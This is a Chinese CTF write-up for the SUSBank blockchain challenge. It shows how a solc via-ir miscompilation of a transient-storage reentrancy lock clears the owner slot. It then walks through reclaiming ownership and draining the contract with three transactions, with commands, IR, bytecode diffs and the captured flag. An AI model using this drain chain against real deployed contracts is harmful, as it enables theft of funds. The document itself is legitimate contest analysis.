# [SUSCTF@2026 273] SUSBank — Writeup

## 题目与已知条件

- **题号 / 名称 / 分类 / 难度 / 分值**：273 SUSBank / BlockChain·Easy / 400（`game9-challenges.json`：`score_rule{initial:400, minimum:200, decay:25}`，同文件快照 `score=361`；题面 `题面.md` 头部写「371分」；平台 `/api/game/9/solve` 里 273 记录 `"score":221` —— 动态计分，三处口径不同属正常）
- **赛事 / 队伍**：SUSCTF@2026 正赛（平台 `ctf.seusus.com`，`game_id=9`）；队伍 Lucifer / team 239
- **出题人**：zysgmzb
- **授权目标 / 附件**：`exp/seusus-ctf/chal/9/273-SUSBank/SUSBank_attachment.zip`（2983 B，sha256 `74fe6aa13e9ea7a4ce5a574ff48d3a3feac2239dd19a2c2711445d3c445aed10`）→ 解包 3 个源文件；目标 = 平台下发的容器（内网 8080，本机经隧道映射到 `127.0.0.1:18082`），容器内跑 anvil `chainId=31337` + 一个 Python http.server 前端
- **题面原文**（逐字）：

  > 有了最先进重入锁技术的加持，SUS银行肯定不会再被嗨客攻击力
  >
  > 出题人：zysgmzb

- **附件清单**（解包后落盘 `exp/seusus-ctf/273-SUSBank/chal/SUSBank/`，无隐藏字符、无额外压缩条目）：

  | 文件 | 大小 | sha256 | 作用 |
  |---|---|---|---|
  | `src/SUSBank.sol` | 3912 B | `4a58e7340914a2784b00634c649ea42df119b57e4bb693a901107899e3e9a90a` | 目标合约（**`pragma solidity 0.8.30;`** ← 版本指纹即线索）|
  | `src/Setup.sol` | 854 B | `eb4ab38ca730879939a4c0e6806647945c04fb00eeb982e9b02ea5490100df49` | 部署 + 判据：`isSolved() { return address(target).balance == 0; }`，初始给 target 100 ETH、player 1 ETH |
  | `interface/ISUSBank.sol` | 1611 B | `3f9af0100f91dad200f3bf9ba40ee6b702f5925ca293a39a30c87a25530dc60d` | 接口 + 事件 |

- **Flag 格式要求**：小写前缀 `susctf{...}`，花括号内**大小写敏感**（本题大小写混合，必须逐字照抄）。
- **本题灵魂（先给结论）**：solc 0.8.30 的 **IR 流水线（`--via-ir`）**把瞬时存储变量上的 `delete locked` 编译成了「**持久化**」SSTORE 且落在 slot 0 —— 而 slot 0 正是 `owner`。于是任何一次成功的 `deposit()` / `withdraw()` 都把 owner 清成 `0x0`，`initialize()` 的 `require(owner == address(0))` 重新成立 → 抢 owner → `onlyOwner` 的 `emergencyWithdraw` 提空银行 100 ETH。题面那句「有了最先进重入锁技术的加持」的笑点就在这里：**重入锁没有被绕过，它把 owner 一起抹了。**

## 关键事实（初始盘点）

全部为实机原始回显，逐条附证据文件。

- `zipfile.ZipFile(...).infolist()` → 6 个条目 = 3 个目录 + 3 个文件（`SUSBank/src/SUSBank.sol` 3912 B、`SUSBank/src/Setup.sol` 854 B、`SUSBank/interface/ISUSBank.sol` 1611 B），无隐藏/额外条目 ⇒ 攻击面只有这三个源文件；而 `SUSBank.sol:2` 的 `pragma solidity 0.8.30;` 与 `:13` 的 `uint256 private transient locked;` 就是全部线索。
- `bin/solc-0.8.30.exe --base-path chal --optimize --via-ir --ir chal/SUSBank/src/Setup.sol` → IR 共 **5560 行**（`build/ir.raw.txt`，528990 B），`delete locked` 出现 **4 次**（行 2075 / 2139 / 5257 / 5321），**每一处的下一行都是 `storage_set_to_zero_t_uint256(0x00, 0)`**；同一段里 `locked = 1` 走的是 `update_transient_storage_value_offset_0_t_uint256_to_t_uint256(0x00, _12x)` ⇒ 「上锁」走**瞬时**存储（tstore 0）、「解锁」走**持久化**清零（sstore 0）（`evidence/01_ir_delete_locked.txt`，2597 B）。
- `solc --storage-layout`（`build/layout.txt`，3062 B）→ `owner` slot 0、`totalSupply` 1、`balances` 2、`delegations` 3、`paused` 4，**`locked` 不在持久化布局里** ⇒ 瞬时命名空间与持久化命名空间是**两套独立编号**、都从 0 起 ⇒ 持久化 slot 0 = `owner`，两套编号一撞，「解锁」这一行变成了「清 owner」。
- `python exp/run_local.py`（`--via-ir` 产物，`evidence/02_local_test_viayul_OK.txt`）→ `[A] after deposit() owner()=0x0000000000000000000000000000000000000000 slot0=0x0000000000000000000000000000000000000000000000000000000000000000 bankBal=100000000000000000001` ⇒ **一次成功 `deposit()` 真的把 owner 清 0** —— 不是文本观察，是 EVM 执行后的存储读回。
- 同一脚本换 legacy 产物（`evidence/04_local_test_legacy_NOBUG_control.txt`）→ `deposit()` 仍 `status=1`，但 `[A] after deposit() owner()=0x5FbD…aa3`（**纹丝不动**）、`[A] initialize(player) -> status=0`、`[A] emergencyWithdraw(player) -> status=0`、`RESULT: attack_solved=False` ⇒ **legacy 代码生成路径没有这个缺陷**，A/B 差异把「洞」钉死在编译流水线上。
- `python exp/run_local_signed.py`（私钥签名发送，线上同款路径，`evidence/03_local_test_signed_OK.txt`）→ `[1] deposit(1 wei)` tx `061da301…` status=1 → `owner after deposit = 0x000…000`；`[2] initialize` tx `b63b259d…`；`[3] emergencyWithdraw` tx `81f07806…` → `[*] AFTER: bankBalance=0 paused=True` / `isSolved=True` ⇒ 排除「只有 unlocked 节点账户能打」的特例。
- `python exp/probe273.py <rpc> <target>` → `[target] 0xeBF03b86464137a9FD5A5953114113238116Cf56 code size=2951`（`exp/SUSBank/out_recon.txt`，2018 B）；`[setup] 0xCD38462d388AFb03c798488E520014E2dE7903b6 runtime size = 381 bytes`（`exp/SUSBank/out_sel.txt`，1964 B）；本地两套构建为 `legacy 4056 B` / `via-ir 2951 B`（`out/diag_legacy.txt` / `out/diag_viayul.txt`）⇒ 线上 runtime 长度 = **via-ir** 的长度（legacy 会多 1105 B）⇒ 线上是 `--via-ir` 构建，洞在。
- `exp/SUSBank/out_sel.txt` 的选择器扫描表 → `d0e30db0 deposit()`、`c4d66de8 initialize(address)`、`6ff1c9bc emergencyWithdraw(address)`、`8da5cb5b owner()`、`5c975abb paused()` 全部命中 target；`64d98f6e isSolved()` 只在 setup ⇒ 三个要害函数直接在 target 上，**`target_address` 本身就是 SUSBank**（不是 Setup 包装）。
- `cast/eth_getBlockByNumber` 逐块回看（`out_recon.txt`）→ `block 1 tx ac14a84e… value=101000000000000000000 created=0xCD38462d388AFb03c798488E520014E2dE7903b6` ⇒ 部署者一次性打进 101 ETH，由 Setup 构造函数拆成「100 ETH 进银行 + 1 ETH 给玩家」；`block 2 tx 2d2b291a…`（`from=0x30E675…` 即 player、`to`=target、`value=1`、`input_len=4 starts=d0e30db0`、`status=1 gasUsed=52820`）⇒ 这是线上第一笔试打，selector 正是 `deposit()`。
- 未通关对照：`GET /flag` → `403 {"solved": false, "message": "尚未满足通关条件。"}`（`out/solve_remote.log` 第 63 行，4330 B）⇒ 判据是**平台侧读链**（`Setup.isSolved()`），不是某个前端按钮。
- `GET /instance` → `{"state":"running","instance":{"rpc_path":"/rpc/60ALIR4PaUrRVKc4hCuigIQ44nmYQtVR","target_address":"0xeBF03b…","player_address":"0x30E675E60A7c582F20169678847AeD6f52DBD09e","player_private_key":"0x4bd9ee1d…d056be"}}`（`out/solve_remote.log` 第 7–24 行）⇒ 前端 `/assets/app.js` 明文下发 **RPC 路径 + 玩家地址 + 玩家私钥**，无需登录/签名即可用玩家身份发交易。

## 关键假设（可证伪）

| # | 假设 | 验证方式 | 结论 |
|---|---|---|---|
| 1 | `delete locked`（瞬时变量）被编译成**持久化** SSTORE，落到 slot 0 = `owner` | `solc-0.8.30 --via-ir --ir` 看 IR；`--storage-layout` 对照 slot 编号 | ✅ **证实**：IR 里 4 处 `"delete locked"` 的**下一条全是** `storage_set_to_zero_t_uint256(0x00, 0)`；`layout.txt` 中 `owner=slot 0` 且 `locked` 不在持久化布局（判据：4/4 处 + slot 编号一致） |
| 2 | 「IR 里有 bug」≠「线上有 bug」—— 线上用的是默认 legacy 流水线 | 线上取 `eth_getCode(target)`，与本地两套构建比长度并逐字节比 | ❌ **证伪**：线上 runtime = **2951 B**（legacy 为 4056 B）；`exp/SUSBank/code_target.hex` 与本地 `--via-ir` 产物**代码体逐字节相同**（判据：长度 + 逐字节 diff） |
| 3 | 该缺陷在真实 EVM 上可执行、可打穿（不只是文本现象） | anvil 部署 0.8.30 `--via-ir` 产物，跑 `deposit → initialize → emergencyWithdraw` | ✅ **证实**：deposit 后 `owner()=0x000…000`、`slot0` 全零；三步后 `bankBal=0`、`isSolved=True`（`evidence/02`） |
| 4 | 既然是「编译器的锅」，那 legacy 路径应当一样有洞 | 同一脚本换 `BUILD_JSON=combined.json`（legacy 产物）重跑 | ❌ **证伪**：owner 全程不变，`initialize`/`emergencyWithdraw` 均 `status=0`，`RESULT: attack_solved=False`（`evidence/04`） |
| 5 | 无锁保护的 `receive()` 也能触发清零（不必走 `deposit()` 的 selector） | 对第二个部署发**空 calldata** 裸转账 1 wei | ❌ **证伪**：`[B] after receive() owner()=0xe7f17…`（不变）⇒ `receive()` 不带 `reentrancyGuard`，从不执行 `delete locked`；触发点必须是有守卫的 `deposit()`（`0xd0e30db0`） |
| 6 | 是 0.8.30 的老 bug，升到 0.8.33 / 0.8.34 就修了 | 各版本下 solc 二进制、bump pragma、比对 `--via-ir` 的 IR | ❌ **证伪**：三版 IR 形态完全一致（`delete locked` 各 4 处，紧随同样的持久化清零）⇒ 不是已修的老 bug，而是 IR 后端的通用降级 |
| 7 | 平台 `/instance` 的 `target_address` 是 Setup 包装（要先 `.target()` 解包） | 按惯例对 `target_address` 调 `target()`、再读 `paused()` | ❌ **证伪**：真机抛 `web3.exceptions.ContractLogicError: ('execution reverted', '0x')`，把整个流程打断（`out/solve_remote.log` 第 26–62 行）；`out_sel.txt` 的选择器表也证明要害函数直接在 target 上 |

> 每条假设都有判定实验与明确 ✅/❌；无判据的猜测一律未列入。

## 实际步骤与命令

### 1. 解包、静态盘点（先穷举入口，再谈攻击）

```python
import zipfile
z = zipfile.ZipFile(r'exp/seusus-ctf/chal/9/273-SUSBank/SUSBank_attachment.zip')
[print(i.file_size, i.filename) for i in z.infolist()]
```

观察：6 个条目 = 3 个目录 + 3 个文件（3912 / 854 / 1611 B），无额外条目、无目录穿越 ⇒ 攻击面就是这三个 `.sol`。逐入口读完后：`balances`/`delegations` 账本自洽、`withdraw()` 是标准 CEI、`reentrancyGuard` 的 `require(locked == 0)` 由瞬时的 `tstore(0)` 正确维护 ⇒ **重入这条路是死的**，唯一可疑点是 `transient` 变量上的 `delete`。

### 2. 装与题面同版本的编译器，取 IR 铁证 + 存储布局

```bash
# 官方二进制取自 binaries.soliditylang.org（另下 0.8.31/0.8.32/0.8.33/0.8.34 做版本对照）
bin/solc-0.8.30.exe --base-path chal --optimize --via-ir --ir chal/SUSBank/src/Setup.sol > build/ir.raw.txt

# 输出是 UTF-16，用 python 读并对齐「delete locked」的下一行
python -c "t=open('build/ir.raw.txt','rb').read().decode('utf-16'); ls=t.splitlines(); \
[print(n+1, ls[n].strip(), '||', ls[n+1].strip()) for n,l in enumerate(ls) if 'delete locked' in l]"
```

观察：IR 共 5560 行，`delete locked` 出现 **4 次**（行 2075 / 2139 / 5257 / 5321），**每一处的下一行都是 `storage_set_to_zero_t_uint256(0x00, 0)`**；同段内 `locked = 1` 是 `update_transient_storage_value_offset_0_t_uint256_to_t_uint256(0x00, _120)` ⇒ 「上锁」用瞬时存储、「解锁」用持久化清零。原文（`evidence/01_ir_delete_locked.txt`）：

```text
/// @src 1:591:601  "locked = 1"
let _120 := convert_t_rational_1_by_1_to_t_uint256(expr_140)
update_transient_storage_value_offset_0_t_uint256_to_t_uint256(0x00, _120)   <-- TSTORE(0,1)  OK
let expr_141 := _120
/// @src 1:611:612  "_"
modifier_whenNotPaused_252()
/// @src 1:622:635  "delete locked"
storage_set_to_zero_t_uint256(0x00, 0)                                       <-- SSTORE(0,0)  BUG
```

```bash
bin/solc-0.8.30.exe --base-path chal --storage-layout chal/SUSBank/src/SUSBank.sol > build/layout.txt
```

观察：`owner` slot 0、`totalSupply` 1、`balances` 2、`delegations` 3、`paused` 4，**`locked` 不在持久化布局里** ⇒ 瞬时 slot 0 与持久化 slot 0 是两套编号，持久化 slot 0 = `owner` ⇒ 「解锁」= 清 owner。

### 3. 本地真 EVM 跑 A/B（把「文本现象」变成「执行结果」+ 负控）

```bash
# 本机没有 solc/foundry/web3 —— 全部自装：bin/solc-0.8.30.exe + bin/foundry/{anvil,cast,forge}.exe
# 两套字节码：build/combined.json（默认 legacy）与 build/combined_viayul.json（--via-ir）
D:\AI\dsh\ctf-venv\Scripts\python.exe exp\run_local.py
```

观察：`--via-ir` 产物（`evidence/02_local_test_viayul_OK.txt`，3598 B）—— `[A] after deposit() owner()=0x0000…0000 slot0=0x000…000 bankBal=100000000000000000001` ⇒ 一次成功 `deposit()` 真的把 owner 清 0；随后 `[A] initialize(player) -> status=1`（owner = player）、`[A] emergencyWithdraw(player) -> status=1 gasUsed=54515`、`bankBal=0`、`isSolved=True`。**洞可打穿，且是真的 EVM 执行。**

```powershell
$env:BUILD_JSON='combined.json'; D:\AI\dsh\ctf-venv\Scripts\python.exe exp\run_local.py
```

观察：legacy 产物负控（`evidence/04_local_test_legacy_NOBUG_control.txt`，3504 B）—— `deposit()` 仍 `status=1`，但 `[A] after deposit() owner()=0x5FbD…aa3`（**不变**），`initialize(player) -> status=0`、`emergencyWithdraw(player) -> status=0`、`RESULT: attack_solved=False ; control owner_untouched=True` ⇒ legacy 没有这个缺陷。**A/B 只差一个编译开关，行为却完全相反** —— 这是把「洞」钉在编译流水线上的决定性实验。

```bash
D:\AI\dsh\ctf-venv\Scripts\python.exe exp\run_local_signed.py
```

观察：私钥签名路径（与线上同款，`evidence/03_local_test_signed_OK.txt`）—— `[1] deposit(1 wei)` tx `061da3013a3417f536910b037643f1124802bdff574f97ee89a290863d33fefd` status=1 gasUsed=52820 → `owner after deposit = 0x000…000`；`[2] initialize` tx `b63b259d…` status=1；`[3] emergencyWithdraw` tx `81f07806…` status=1 → `[*] AFTER: bankBalance=0 paused=True playerBalance=10100999724582542095772` / `isSolved=True` ⇒ 签名发送路径同样成立，排除「只有 unlocked 节点账户能打」。

### 4. 线上只读取证：量 runtime code，判定部署用的是哪条流水线

```bash
D:\AI\dsh\ctf-venv\Scripts\python.exe exp\probe273.py <rpc> 0xeBF03b86464137a9FD5A5953114113238116Cf56
D:\AI\dsh\ctf-venv\Scripts\python.exe exp\diag_build.py --rpc <rpc> --setup 0xCD38462d388AFb03c798488E520014E2dE7903b6
```

观察：`[target] 0xeBF03b… code size=2951`（`exp/SUSBank/out_recon.txt`）、`[setup] 0xCD38462d… runtime size = 381 bytes`（`out_sel.txt`）；本地两套构建 `legacy codegen len=4056` / `via-ir len=2951`（`out/diag_legacy.txt` / `out/diag_viayul.txt`）⇒ 线上长度 = via-ir 的长度，**legacy 对不上** ⇒ 线上是 `--via-ir` 构建，洞在。

本轮复核把这条判据从「长度相等」升级为「代码体相同」（用落盘的线上 bytecode 与本地产物逐字节 diff）：

```python
python - <<'PY'
import json, pathlib
root = pathlib.Path(r'D:\AI\deepseek harness\dsh666')
ct = (root/'exp/SUSBank/code_target.hex').read_bytes().decode('ascii').strip()      # 线上 eth_getCode
rt = json.loads((root/'exp/seusus-ctf/273-SUSBank/build/combined_viayul.json').read_text(encoding='utf-8'))\
        ['contracts']['SUSBank/src/SUSBank.sol:SUSBank']['bin-runtime'].strip()
a, b = bytes.fromhex(ct), bytes.fromhex(rt)
diff = [i for i in range(2951) if a[i] != b[i]]
print('len', len(a), len(b), 'diff offsets', min(diff), max(diff), 'count', len(diff))
print('code body [0:2908) identical:', a[:2908] == b[:2908])
print('tail [2940:2951) identical:', a[2940:] == b[2940:])
PY
```

观察：`len 2951 2951`、`diff offsets 2908 2939 count 32`、`code body [0:2908) identical: True`、`tail [2940:2951) identical: True` —— 差异**全部**落在 32 字节的 IPFS 元数据哈希里（线上 `fd12f5627f836a95…df95` vs 本地 `db82d8e70ee5a894…3158`，源码路径/输入不同所致），尾部 `64 73 6f 6c 63 43 00 08 1e 00 33` = `dsolcC` + **0.8.30**（`0x081e`）逐字节一致 ⇒ **线上就是这份 via-ir 产物**，指纹判据从「长度」强化到「代码体」。

### 5. 线上探服务：`/instance` 直接给 RPC 路径与玩家私钥

```bash
curl -s http://127.0.0.1:18082/instance
curl -s http://127.0.0.1:18082/assets/app.js
curl -s http://127.0.0.1:18082/flag
```

观察：服务与 flag 通道探测（`out/solve_remote.log` 第 1–24、63 行）—— `GET / -> 200 len 2695`、`scripts: ['/assets/app.js']`、`harvested paths: ['/environment/${action}', '/flag', '/instance']`；`/instance` → `{"state":"running","instance":{"rpc_path":"/rpc/60ALIR4…","target_address":"0xeBF03b…","player_address":"0x30E675…","player_private_key":"0x4bd9ee1d…d056be"}}` ⇒ **无需登录/签名即可用玩家身份发交易**；同时 `/flag` → `403 {"solved": false, "message": "尚未满足通关条件。"}` ⇒ 判据是平台侧读链。

### 6. 三笔交易 → 平台出旗

```bash
# 零探针直打：连 /instance → 发三笔 → 读 owner/余额 → 拉 /flag（一条脚本走完）
D:\AI\dsh\ctf-venv\Scripts\python.exe exp\solve273_direct.py
```

观察：三笔交易 status 全 1（`a1ab24ac…` deposit / `133b89cc…` initialize / `88a71545…` emergencyWithdraw），`owner()` 轨迹 `0xcd38…`（= Setup）→ `0x0000000000000000000000000000000000000000` → player，银行 100 ETH → 0、玩家 ≈ 100.999 ETH；随后 `GET /flag` → **HTTP 200** `{"solved": true, "flag":"susctf{lNTeR35TINg_Tr@nslENt-sTORAg3-TrOu6IE-IN-501-ZO26-10}"}`。真机执行前的同一实例原始探查（`exp/SUSBank/out_recon.txt`）：

```text
=== block 2  txs=1 ===
  tx 2d2b291a6fd15a32cf66e2f60c1a3d966cf8c81bbb5a9e7391bfc6118da4a451
     from=0x30E675E60A7c582F20169678847AeD6f52DBD09e to=0xeBF03b86464137a9FD5A5953114113238116Cf56 value=1 nonce=0
     input_len=4 starts=d0e30db0
     status=1 gasUsed=52820
[target] 0xeBF03b86464137a9FD5A5953114113238116Cf56 code size=2951
[setup]  0xCD38462d388AFb03c798488E520014E2dE7903b6 runtime size = 381 bytes
```

（`input_len=4 starts=d0e30db0` 正是 `deposit()` 的选择器，`gasUsed=52820` 与本地 via-ir 构建的 `gasUsed=52820` **完全相同**。）

## 证据与产物路径

全部路径已在工作区用 `Test-Path` / `Get-FileHash` 逐个核过（46/46 存在），下表大小与 sha256 为实测值。

**输入与源码**

- `exp/seusus-ctf/chal/9/273-SUSBank/SUSBank_attachment.zip` — 原始附件（2983 B，sha256 `74fe6aa13e9ea7a4ce5a574ff48d3a3feac2239dd19a2c2711445d3c445aed10`）
- `exp/seusus-ctf/chal/9/273-SUSBank/题面.md` — 题面原文（152 B，sha256 `dbe911afd9202e2c02356c99e51008d6ba3815e2293dc45f67e28caabc69c2e9`）
- `exp/seusus-ctf/273-SUSBank/chal/SUSBank/src/SUSBank.sol` — 目标合约（3912 B，sha256 `4a58e7340914a2784b00634c649ea42df119b57e4bb693a901107899e3e9a90a`）
- `exp/seusus-ctf/273-SUSBank/chal/SUSBank/src/Setup.sol` — 部署 + 判据（854 B，sha256 `eb4ab38ca730879939a4c0e6806647945c04fb00eeb982e9b02ea5490100df49`）
- `exp/seusus-ctf/273-SUSBank/chal/SUSBank/interface/ISUSBank.sol` — 接口（1611 B，sha256 `3f9af0100f91dad200f3bf9ba40ee6b702f5925ca293a39a30c87a25530dc60d`）
- `exp/seusus-ctf/game9-challenges.json` — 平台题面元数据（7207 B，sha256 `8806303524e3b10af6b8c3b90fde31b05af0d3a72a555c84c7d56bece333ca75`）
- `exp/mcp-browser/solve_raw.txt` — 平台解题流水（3700 B，sha256 `769ea853ca5e9eceee1cb2899cec4708a981e0f6e102611959f25c571aa18a93`；含 `"challenge_id":273,"challenge_name":"SUSBank","team_id":239,"solved":true,"score":221`）

**编译产物（IR / 字节码 / 布局）**

- `exp/seusus-ctf/273-SUSBank/build/ir.raw.txt` — **未优化 Yul IR 全文**（528990 B，UTF-16，sha256 `d0149074d19e96df925ff1a4b2134d1c2f534ed4379ea3e7a2b19e6453d653df`）
- `exp/seusus-ctf/273-SUSBank/build/ir.opt.txt` — 优化后 IR（209456 B，sha256 `29e96f1a859fcff60667de69177aa40e8a88d4254e5f17e2b59dfcdee46a09ee`）
- `exp/seusus-ctf/273-SUSBank/build/combined.json` — legacy codegen 字节码（38432 B，sha256 `4e6a4c4810d5868e3364c1e981c12e33d5611db06399032d1a121f3c390850f0`）
- `exp/seusus-ctf/273-SUSBank/build/combined_viayul.json` — **`--via-ir` 字节码（有洞的那份）**（31938 B，sha256 `373c226a0e9c4b2206375721e3a60eac417b756acbc64aa8fd716c5b7cd76d42`）
- `exp/seusus-ctf/273-SUSBank/build/layout.txt` — 存储布局（3062 B，sha256 `0d4e5ef4136696e93bc3f6318ae9e27245dced142844a444b241c166735b7ad7`）
- `exp/seusus-ctf/273-SUSBank/bin/solc-0.8.30.exe` — 与题面同版本编译器（10314240 B，sha256 `ccbd3ed44d5fbd26fe039702d403421f1212d2e8752e3cbe3bfd074986911586`）

**执行回显（本地 A/B + 私钥签名路径）**

- `exp/seusus-ctf/273-SUSBank/evidence/01_ir_delete_locked.txt` — IR 铁证（2597 B，sha256 `fdf5ac27f1ca98182f3f3b395f2c2b3c3c7d7a9f5bed765cdd73a0e565d69b08`）
- `exp/seusus-ctf/273-SUSBank/evidence/02_local_test_viayul_OK.txt` — **via-ir 本地执行成功**（3598 B，sha256 `8f32345a3d557dea7ce64af68aeab2e8ba6206a77d025940dd4be730871cb691`）
- `exp/seusus-ctf/273-SUSBank/evidence/03_local_test_signed_OK.txt` — 私钥签名路径本地执行（3046 B，sha256 `af1dbbbb5f0a07b10148f628f925f69657dca96911807286613fea983a290682`）
- `exp/seusus-ctf/273-SUSBank/evidence/04_local_test_legacy_NOBUG_control.txt` — **legacy 负控：无洞**（3504 B，sha256 `8721c1ba2525d25620d379aeb1d8afc5767d3cce57aaed3cda7e3d2c1247990f`）
- `exp/seusus-ctf/273-SUSBank/out/local_test_viayul.txt` / `out/local_test_signed.txt` — 与 evidence/02、03 逐字节同（3598 B / 3046 B，sha256 同上）
- `exp/seusus-ctf/273-SUSBank/out/diag_viayul.txt` — 本地 via-ir 部署指纹（1300 B，sha256 `5dfc1238755380195aaf77fb34e0c5be4e28dc9bece90d66c77be83e60233ff4`；`code length = 2951 bytes` / `keccak256 = 0x8ad2cd75df2fe85a97c0c41df59cf6928337c04cabd2ac3c813301bf74f8ffd4` / `local build via-ir … IDENTICAL`）
- `exp/seusus-ctf/273-SUSBank/out/diag_legacy.txt` — 本地 legacy 部署指纹（1286 B，sha256 `3eceae6407e2a83d676934b147f690bd44d6c30125df021695249c71b3a6ae7c`；对照行 `code length = 4056 bytes` + `keccak256 = 0xdae89d40af4530fc74fb36546bd75ebcf8a80647e5a77e98e32ed0b0be236561`）
- `exp/seusus-ctf/273-SUSBank/out/rehearsal.txt` — mock 容器全流程彩排（6230 B，sha256 `4f4aa0e6ba488d23c13fc7b84ef35b980ea9f3356fc89ef33102d2f99586ec55`；末尾 `SUSCTF{mock_local_rehearsal_flag}` 是**本地假 flag**，仅证明取旗管道可用）

**线上只读取证（另一目录，同一实例）**

- `exp/SUSBank/out_recon.txt` — 逐块回看 + `[target] … code size=2951`（2018 B，sha256 `dea1a42722de8dc9ea59d91a2540e225939d17c94b738aabdd06cce3d051db6d`）
- `exp/SUSBank/out_sel.txt` — 12 个候选选择器的命中矩阵 + runtime 长度（1964 B，sha256 `6e57d3f55f4f4934f7a7ebc03fb4ea886e398ff0bae229116b79b9d530a24525`）
- `exp/SUSBank/code_target.hex` — **线上 target runtime 原始字节的 hex（5902 B = 2951×2）**（sha256 `9d9de6502cce164d1bd8ad35883c9f6f1ff1e202a620d087fd63408be2e8df67`）
- `exp/SUSBank/code_setup.hex` — 线上 setup runtime 的 hex（762 B = 381×2，sha256 `896825cd2dd20d8597252c163cd0ec338bc09ef7e614a11b1d237216975b305f`）
- `exp/SUSBank/disasm_target.txt` — 线上 runtime 反汇编（51168 B，sha256 `78c00ee09a8bd267786d742998e92f6e272e96cb2947a2ed795624938558b3d3`）
- `exp/seusus-ctf/273-SUSBank/out/solve_remote.log` — 线上服务探测 + 探针翻车现场 + 未通关 `403`（4330 B，sha256 `4d59c94bd58a1f27e76b2d68b3602ae0c57e8c1375af78ba533ee39e2b53919f`）

**脚本与台账**

- `exp/seusus-ctf/273-SUSBank/exp/solve273_direct.py` — **本 WP 的 exp**：一条脚本走完探服务 → 三笔交易 → 读 owner/余额 → 拉 `/flag`（5407 B，sha256 `a4bd9b69a2080b6220fece4e2184918a59c4234eec0ab96193b034806537123a`）
- `exp/seusus-ctf/273-SUSBank/exp/exploit.py` — 参数化利用脚本（`--rpc/--key/--setup/--player/--bank/--no-emergency`，9143 B，sha256 `ba137e116e0216694a8d594a7b9826e71ba8363d09c8d66477b71145ed049f6f`）
- `exp/seusus-ctf/273-SUSBank/exp/run_local.py` — A/B 复现的一条命令驱动（1980 B，sha256 `6571182a5bed9222fb5f466d1c10238c9c47591417d2acdb0f514dda98f5a4f9`）
- `exp/seusus-ctf/273-SUSBank/exp/local_test.py` — 上面的驱动实际调用的执行体（5396 B，sha256 `58b5fa96ca886b3495c6937357a442f5d1c4ce5d2fc0f596eb38a07b8d69eaf7`）
- `exp/seusus-ctf/273-SUSBank/exp/run_local_signed.py` — 私钥签名路径（3283 B，sha256 `32880fad0b4e86eab426b7f701a7cbdcdbe93b27bd4af77f510598b651bd2be2`）
- `exp/seusus-ctf/273-SUSBank/exp/diag_build.py` — 线上/本地字节码指纹比对（2846 B，sha256 `394d92cd62369c6e197612528308cd4af160d8ff355692d3290bc7a6e1f9c8a8`）
- `exp/seusus-ctf/273-SUSBank/exp/probe273.py` — 候选函数接口探测（1474 B，sha256 `bd8e63bb271ca7aea6905c2c46b67c9a01e4a28e2d4190dc9950182684efb716`）
- `exp/seusus-ctf/273-SUSBank/exp/mock_service_rehearsal.py` — 伪造容器 8080 全流程彩排（7544 B，sha256 `56fccbcb03337ec3713a3c52064f3cd15f4704d20b2e141809907a5256b0e883`）
- `exp/seusus-ctf/273-SUSBank/exp/RUN_LIVE.ps1` — 起隧道 → 探服务 → 打三笔 → 探 flag 的一条命令入口（1877 B，sha256 `e43f3ef869e916e78a163646124b98037cdcc5f5a68f893eb8a4adbc1f7f5343`）
- 台账：`exp/seusus-ctf/273-SUSBank/flag-ledger.md`（5111 B，sha256 `f887f1531b8a070b1104684200dace078dfd9a4f6da05c0863ef45a3f378c789`）、`evidence-index.md`（3373 B，sha256 `b562a762d0ffefd3fd3297df553d18ab3cc4a30316cc11df0e3849e58c9281f7`）、`challenge-board.md`（1413 B，sha256 `7d0e9430aa86111101e56a8bb22a6f3e8bd83df3867a1f70b2885e0730cd20f6`）、工作区根 `flag-ledger.md`（13859 B，sha256 `56ccc40278fc6dceff00bacd1da4b91694724aee6adf438a00d594e61ba48b59`，273 记录在第 18 行）

## 有效路线

一句话链路：`题面「最先进重入锁」+ 源码 uint256 transient locked → 装同版本 solc 编 --via-ir 取 IR，看到 delete locked → storage_set_to_zero_t_uint256(0x00,0)（持久化 slot0 = owner）→ --storage-layout 确认 owner=slot0 → anvil 本地 A/B 证明 via-ir 可打穿、legacy 无洞 → 线上量 target runtime 2951 B（via-ir 指纹）→ /instance 白拿 rpc_path + 玩家私钥 → 三笔交易 deposit(1 wei) / initialize(player) / emergencyWithdraw(player) → 银行 100 ETH 归 0、isSolved=True → GET /flag 出旗`

## 失败与调整

- **只编 legacy 路径会得出「利用不成立」的错误结论**：`solc --optimize`（默认 legacy）编出字节码、anvil 部署、跑同一利用脚本 → `deposit()` 成功但 `owner()` 纹丝不动、`initialize` 直接 revert，差点据此否掉整条思路 ⇒ 调整：**两套都编、各部署一次、跑同一个脚本**（`--combined-json abi,bin` vs `--combined-json abi,bin --via-ir`），差异才是结论；回显见 `out/local_test.txt`（legacy）与 `out/local_test_viayul.txt`（via-ir）。
- **让探针把主流程掀翻了**：平台 `/instance` 给的 `target_address` 本身就是 SUSBank（不含 Setup 包装），通用脚本按惯例去 `target_address.target()` 找 Setup、又读 `paused()` → 真机 `web3.exceptions.ContractLogicError: ('execution reverted', '0x')`，异常把整个流程打断（`out/solve_remote.log` 第 26–62 行）⇒ 调整：探针全部走容错 `eth_call`（失败即跳过），或干脆学 `solve273_direct.py` **一条探针都不要**，直接发三笔 + 事后读 `owner()`/余额。
- **纯 python EVM 装不上**：`pip install eth-tester / py-evm` 失败（`safe-pysha3` 无 wheel、本地编译不过）⇒ 调整：放弃纯 python 方案，改下 foundry 的 `anvil.exe`（`bin/foundry/`，foundry v1.8.5 win32_amd64）跑**真实字节码**，反而拿到了比模拟器更硬的证据。
- **anvil 跨进程被回收**：anvil 用后台 job 起 → 跨 tool 调用时进程被回收，8545 拒连 ⇒ 调整：在**同一个 pwsh 进程内**由 python `subprocess.Popen` 驱动（`run_local.py` 的做法），脚本 `finally` 里 kill。
- **web3 v8 签名发交易缺 chainId**：节点回 `-32003 invalid chain id for signer` ⇒ 调整：`tx["chainId"] = w3.eth.chain_id`（`exploit.py` 的 `Sender.send`，第 114 行）。
- **本机全局代理污染本地隧道**：全局 `HTTPS_PROXY=127.0.0.1:7897`，打本地隧道端口会被绕进代理 ⇒ 调整：`os.environ.setdefault("NO_PROXY", "127.0.0.1,localhost")`（`exploit.py` 第 45–46 行），`RUN_LIVE.ps1` 里则把三个 proxy 变量清空。
